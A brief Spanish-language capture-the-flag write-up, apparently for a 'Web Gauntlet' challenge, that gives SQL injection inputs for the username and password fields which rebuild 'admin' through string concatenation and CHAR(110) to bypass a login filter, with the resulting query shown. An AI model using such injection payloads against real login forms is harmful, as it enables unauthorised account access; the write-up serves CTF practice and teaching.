Basandonos en las querys que vimos en el web gauntlet 2 usamos
```
username -> ad'||'mi'||CHAR(
password -> +110)||'


La query nos queda

SELECT username, password FROM users WHERE username='ad'||'mi'||CHAR( ' AND password='+110)||''
```

y resolvemos el challenge
